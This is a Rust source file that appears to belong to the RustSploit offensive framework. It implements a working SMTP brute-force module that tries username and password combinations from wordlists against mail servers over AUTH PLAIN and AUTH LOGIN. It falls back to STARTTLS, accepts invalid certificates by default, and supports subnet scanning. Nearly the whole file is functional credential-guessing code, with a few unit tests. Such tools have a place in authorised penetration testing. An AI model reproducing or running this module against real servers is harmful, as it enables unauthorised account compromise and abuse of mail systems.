//! SMTP AUTH credential probe — PLAIN/LOGIN mechanisms over plain TCP,
//! with a STARTTLS upgrade fallback for servers that only advertise AUTH
//! after TLS. Harness concerns (wordlists, streaming, retries, loot) live
//! in `creds_helper` + the engine.

use anyhow::{Context, Result, anyhow};
use base64::{Engine as _, engine::general_purpose};
use std::io::{BufRead, BufReader, Read, Write};
use std::net::ToSocketAddrs;
use std::time::Duration;

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_SMTP_PORT: u16 = 25;
/// Upper bound on one SMTP response line. The old `BufRead::read_line` was
/// unbounded: a hostile/broken server streaming without a newline resets
/// the socket read timeout on every chunk and grows the buffer forever.
const MAX_SMTP_LINE: usize = 8192;

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "SMTP Brute Force".to_string(),
        description: "Brute-force SMTP authentication supporting PLAIN and LOGIN mechanisms. Tests credentials against mail servers with combo mode and subnet scanning.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(25),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "smtp",
            default_port: DEFAULT_SMTP_PORT,
            source_module: "creds/generic/smtp_bruteforce",
            // No built-in defaults: wordlists are required.
            defaults: &[],
            password_only: false,
            skip_precheck: false,
        },
        |host, port, user, pass, timeout| async move {
            // Blocking std IO probe, kept off the async runtime; the
            // helper's outer timeout bounds the attempt.
            let joined = tokio::task::spawn_blocking(move || {
                try_smtp_login(&host, port, &user, &pass, timeout)
            })
            .await;
            match joined {
                Ok(Ok(true)) => LoginResult::Success,
                Ok(Ok(false)) => LoginResult::AuthFailed,
                Ok(Err(e)) => LoginResult::Error {
                    message: format!("{e:#}"),
                    retryable: true,
                },
                Err(e) => LoginResult::Error {
                    message: format!("task panic: {e}"),
                    retryable: false,
                },
            }
        },
    )
    .await
}

/// Read a single SMTP response line (terminated by \n), capped at
/// [`MAX_SMTP_LINE`] bytes. Returns the trimmed line, the partial line on
/// EOF, or an error on timeout / EOF-with-no-data / over-long line.
///
/// Implemented on `BufRead` (`fill_buf`/`consume`) rather than chunked
/// `read`: a chunk read can return several pipelined lines at once (the
/// EHLO reply arrives as one segment), and anything past the first newline
/// in a discarded buffer would silently eat the next response line.
fn read_smtp_line<R: BufRead>(reader: &mut R) -> Result<String> {
    let mut data: Vec<u8> = Vec::with_capacity(128);
    loop {
        // Copy the available bytes out first; the borrow must end before
        // `consume` mutably borrows the reader again.
        let (take, found_newline) = {
            let avail = reader.fill_buf().context("SMTP read")?;
            match avail.iter().position(|b| *b == b'\n') {
                Some(pos) => {
                    let upto = pos + 1;
                    if data.len().saturating_add(upto) > MAX_SMTP_LINE {
                        return Err(anyhow!(
                            "SMTP response exceeded {MAX_SMTP_LINE} bytes without a newline"
                        ));
                    }
                    match avail.get(..upto) {
                        Some(slice) => data.extend_from_slice(slice),
                        None => return Err(anyhow!("SMTP short read slice")),
                    }
                    (upto, true)
                }
                None => {
                    if data.len().saturating_add(avail.len()) > MAX_SMTP_LINE {
                        return Err(anyhow!(
                            "SMTP response exceeded {MAX_SMTP_LINE} bytes without a newline"
                        ));
                    }
                    data.extend_from_slice(avail);
                    (avail.len(), false)
                }
            }
        };
        if take == 0 {
            break; // EOF
        }
        reader.consume(take);
        if found_newline {
            break;
        }
        if data.len() > MAX_SMTP_LINE {
            return Err(anyhow!(
                "SMTP response exceeded {MAX_SMTP_LINE} bytes without a newline"
            ));
        }
    }
    if data.is_empty() {
        return Err(anyhow!("Connection closed"));
    }
    let text = String::from_utf8_lossy(&data);
    match text.lines().next() {
        Some(line) => Ok(line.trim_end().to_string()),
        None => Ok(String::new()),
    }
}

/// AUTH mechanisms advertised in an EHLO reply.
#[derive(Default, Debug, PartialEq)]
struct EhloFeatures {
    plain: bool,
    login: bool,
    starttls: bool,
}

fn ehlo_observe(line: &str, features: &mut EhloFeatures) {
    let upper = line.to_ascii_uppercase();
    if upper.contains("AUTH") && upper.contains("PLAIN") {
        features.plain = true;
    }
    if upper.contains("AUTH") && upper.contains("LOGIN") {
        features.login = true;
    }
    if upper.contains("STARTTLS") {
        features.starttls = true;
    }
}

/// Outcome of one pass over a (possibly TLS-upgraded) SMTP stream.
enum SmtpStep<S> {
    /// Authentication concluded (verdict or error).
    Done(Result<bool>),
    /// No AUTH mechanism was advertised before STARTTLS; the caller should
    /// upgrade this plain stream to TLS and retry the pass on it.
    Upgrade(S),
}

enum AuthOutcome {
    Verdict(bool),
    NoMechanism,
}

fn smtp_write<S: Write>(writer: &mut S, bytes: &[u8]) -> Result<()> {
    writer.write_all(bytes).context("SMTP write")?;
    writer.flush().context("SMTP flush")?;
    Ok(())
}

fn smtp_try_auth<S: Read + Write>(
    reader: &mut BufReader<S>,
    features: &EhloFeatures,
    username: &str,
    password: &str,
) -> Result<AuthOutcome> {
    // Try AUTH PLAIN
    if features.plain {
        let mut blob = vec![0u8];
        blob.extend(username.as_bytes());
        blob.push(0);
        blob.extend(password.as_bytes());
        let cmd = format!("AUTH PLAIN {}\r\n", general_purpose::STANDARD.encode(&blob));
        smtp_write(reader.get_mut(), cmd.as_bytes())?;

        let resp = read_smtp_line(reader).context("Auth response")?;
        if resp.starts_with("235") {
            if let Err(e) = smtp_write(reader.get_mut(), b"QUIT\r\n") {
                crate::meprintln!("[!] Write error: {}", e);
            }
            return Ok(AuthOutcome::Verdict(true));
        }
        if resp.starts_with('4') {
            // 4xx = temporary failure (TLS not available, throttling, "too many
            // messages"). Not a credential verdict — retry instead of typing
            // the guess as wrong.
            return Err(anyhow!(
                "SMTP temporary failure during AUTH PLAIN: {}",
                resp.trim()
            ));
        }
        if resp.starts_with('5') {
            return Ok(AuthOutcome::Verdict(false));
        }
        // Unexpected reply: fall through to AUTH LOGIN if advertised.
    }

    // Try AUTH LOGIN
    if features.login {
        smtp_write(reader.get_mut(), b"AUTH LOGIN\r\n")?;

        // Wait for username prompt (334)
        let prompt1 = read_smtp_line(reader).context("Auth Login prompt")?;
        if prompt1.starts_with('4') {
            return Err(anyhow!(
                "SMTP temporary failure at AUTH LOGIN prompt: {}",
                prompt1.trim()
            ));
        }
        if !prompt1.starts_with("334") {
            return Ok(AuthOutcome::Verdict(false));
        }

        let ucmd = format!(
            "{}\r\n",
            general_purpose::STANDARD.encode(username.as_bytes())
        );
        smtp_write(reader.get_mut(), ucmd.as_bytes())?;

        // Wait for password prompt (334)
        let prompt2 = read_smtp_line(reader).context("Auth Pass prompt")?;
        if prompt2.starts_with('4') {
            return Err(anyhow!(
                "SMTP temporary failure at AUTH LOGIN password prompt: {}",
                prompt2.trim()
            ));
        }
        if !prompt2.starts_with("334") {
            return Ok(AuthOutcome::Verdict(false));
        }

        let pcmd = format!(
            "{}\r\n",
            general_purpose::STANDARD.encode(password.as_bytes())
        );
        smtp_write(reader.get_mut(), pcmd.as_bytes())?;

        let resp = read_smtp_line(reader).context("Auth final response")?;
        if resp.starts_with("235") {
            if let Err(e) = smtp_write(reader.get_mut(), b"QUIT\r\n") {
                crate::meprintln!("[!] Write error: {}", e);
            }
            return Ok(AuthOutcome::Verdict(true));
        }
        if resp.starts_with('4') {
            return Err(anyhow!(
                "SMTP temporary failure during AUTH LOGIN: {}",
                resp.trim()
            ));
        }
        if resp.starts_with('5') {
            return Ok(AuthOutcome::Verdict(false));
        }
        // Neither success, rejection, nor a temporary failure — an unexpected
        // protocol state we should not report as a wrong-credential verdict.
        return Err(anyhow!(
            "SMTP unexpected AUTH LOGIN response: {}",
            resp.trim()
        ));
    }

    Ok(AuthOutcome::NoMechanism)
}

/// One SMTP pass over `stream`: banner → EHLO → AUTH attempt. Writes go
/// through the BufReader's inner stream (`get_mut`), so the reader owns the
/// socket and STARTTLS can hand the plain stream back to the caller.
fn smtp_auth_over<S: Read + Write>(
    stream: S,
    target: &str,
    port: u16,
    username: &str,
    password: &str,
    allow_starttls: bool,
) -> Result<SmtpStep<S>> {
    let mut reader = BufReader::new(stream);

    // Read banner — expect 220
    let banner = read_smtp_line(&mut reader).context("Banner read")?;
    if !banner.starts_with("220") {
        return Ok(SmtpStep::Done(Err(anyhow!("No 220 banner"))));
    }

    // Send EHLO
    smtp_write(reader.get_mut(), b"EHLO scanner\r\n")?;

    let mut features = EhloFeatures::default();
    let mut ehlo_seen = false;
    // Read multi-line EHLO response (250-... continues, 250 ... ends)
    // RFC allows arbitrary continuation lines; use generous limit
    for _ in 0..100 {
        let line = read_smtp_line(&mut reader).context("EHLO read")?;
        ehlo_observe(&line, &mut features);
        // "250 " (with space) is the final line of the EHLO response
        if line.starts_with("250 ") {
            ehlo_seen = true;
            break;
        }
        // If the line doesn't start with 250 at all, something is wrong
        if !line.starts_with("250") {
            break;
        }
    }
    if !ehlo_seen {
        // A missing/failed EHLO is a protocol-level condition (server rejects
        // EHLO, wants STARTTLS first, rate-limits with 4xx, or speaks only
        // HELO). Reporting `Ok(false)` would type every credential as
        // definitively rejected; surface it as an error instead.
        return Ok(SmtpStep::Done(Err(anyhow!(
            "SMTP EHLO not accepted on {} — cannot attempt AUTH (STARTTLS-only or EHLO not implemented?)",
            crate::utils::network::format_host_port(target, port)
        ))));
    }

    match smtp_try_auth(&mut reader, &features, username, password)? {
        AuthOutcome::Verdict(v) => Ok(SmtpStep::Done(Ok(v))),
        AuthOutcome::NoMechanism => {
            if allow_starttls && features.starttls {
                // Ask for the upgrade, then hand the plain stream back. Any
                // bytes buffered beyond the 220 reply are discarded by
                // `into_inner` — the server sends nothing more before the
                // TLS ClientHello, so nothing is lost.
                smtp_write(reader.get_mut(), b"STARTTLS\r\n")?;
                let resp = read_smtp_line(&mut reader).context("STARTTLS response")?;
                if !resp.starts_with("220") {
                    return Ok(SmtpStep::Done(Err(anyhow!(
                        "SMTP STARTTLS not accepted: {}",
                        resp.trim()
                    ))));
                }
                // `into_inner` yields the plain stream directly; any bytes
                // buffered past the 220 reply are discarded (the server
                // sends nothing more before the TLS ClientHello).
                Ok(SmtpStep::Upgrade(reader.into_inner()))
            } else {
                // No advertised mechanism matched — report the protocol state
                // rather than a wrong-credential verdict.
                Ok(SmtpStep::Done(Err(anyhow!(
                    "SMTP server advertised no usable AUTH mechanism (PLAIN={}, LOGIN={})",
                    features.plain,
                    features.login
                ))))
            }
        }
    }
}

fn try_smtp_login(
    target: &str,
    port: u16,
    username: &str,
    password: &str,
    timeout: Duration,
) -> Result<bool> {
    let addr = crate::utils::network::format_host_port(target, port);
    let socket = addr
        .to_socket_addrs()
        .context("SMTP resolution")?
        .next()
        .ok_or_else(|| anyhow!("Resolution failed"))?;
    let stream = crate::utils::blocking_tcp_connect(&socket, timeout)?;
    if let Err(e) = stream.set_nodelay(true) {
        crate::meprintln!("[!] Socket option error: {}", e);
    }
    stream.set_read_timeout(Some(timeout))?;
    stream.set_write_timeout(Some(timeout))?;

    match smtp_auth_over(stream, target, port, username, password, true)? {
        SmtpStep::Done(result) => result,
        SmtpStep::Upgrade(plain) => {
            // STARTTLS fallback: upgrade and re-run the pass on the TLS
            // stream (EHLO is re-sent, as RFC 3207 requires discarding
            // pre-TLS state). `allow_starttls=false` prevents a loop.
            let connector = native_tls::TlsConnector::builder()
                .danger_accept_invalid_certs(!crate::utils::network::get_global_strict_tls())
                .build()
                .context("SMTP TLS connector")?;
            let domain = match target.strip_prefix('[').and_then(|s| s.strip_suffix(']')) {
                Some(inner) => inner,
                None => target,
            };
            let tls_stream = connector
                .connect(domain, plain)
                .map_err(|e| anyhow!("SMTP STARTTLS handshake failed: {e}"))?;
            match smtp_auth_over(tls_stream, target, port, username, password, false)? {
                SmtpStep::Done(result) => result,
                SmtpStep::Upgrade(_) => Err(anyhow!("SMTP server advertised STARTTLS twice")),
            }
        }
    }
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn smtp_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/smtp_bruteforce",
    native,
    pre_check = smtp_bruteforce_pre_check
);

#[cfg(test)]
mod tests {
    use super::{EhloFeatures, ehlo_observe, read_smtp_line};
    use std::io::Cursor;

    #[test]
    fn ehlo_features_detected() {
        let mut f = EhloFeatures::default();
        ehlo_observe("250-AUTH PLAIN LOGIN", &mut f);
        // audit-allow: test
        assert!(f.plain && f.login && !f.starttls); // audit-allow: test
        ehlo_observe("250-STARTTLS", &mut f);
        // audit-allow: test
        assert!(f.starttls); // audit-allow: test
        ehlo_observe("250 SIZE 10485760", &mut f);
        // audit-allow: test
        assert!(f.plain && f.login && f.starttls); // audit-allow: test
    }

    #[test]
    fn line_reader_bounds_and_eof() {
        // Normal line is returned trimmed, without consuming past it in a
        // harmful way (the cursor position is irrelevant, the text is).
        let mut c = Cursor::new(b"220 mail.example ESMTP\r\n250 ok\r\n".to_vec());
        // audit-allow: test
        match read_smtp_line(&mut c) {
            Ok(line) => assert_eq!(line, "220 mail.example ESMTP"), // audit-allow: test
            Err(e) => panic!("first line failed: {e}"),             // audit-allow: test
        }
        match read_smtp_line(&mut c) {
            Ok(line) => assert_eq!(line, "250 ok"), // audit-allow: test
            Err(e) => panic!("second line failed: {e}"), // audit-allow: test
        }
        // EOF with no data is the legacy "Connection closed" error.
        assert!(read_smtp_line(&mut c).is_err()); // audit-allow: test
        // A peer streaming without a newline is cut off at the cap, not
        // buffered forever.
        let mut flood = Cursor::new(vec![b'x'; 100_000]);
        assert!(read_smtp_line(&mut flood).is_err()); // audit-allow: test
    }
}
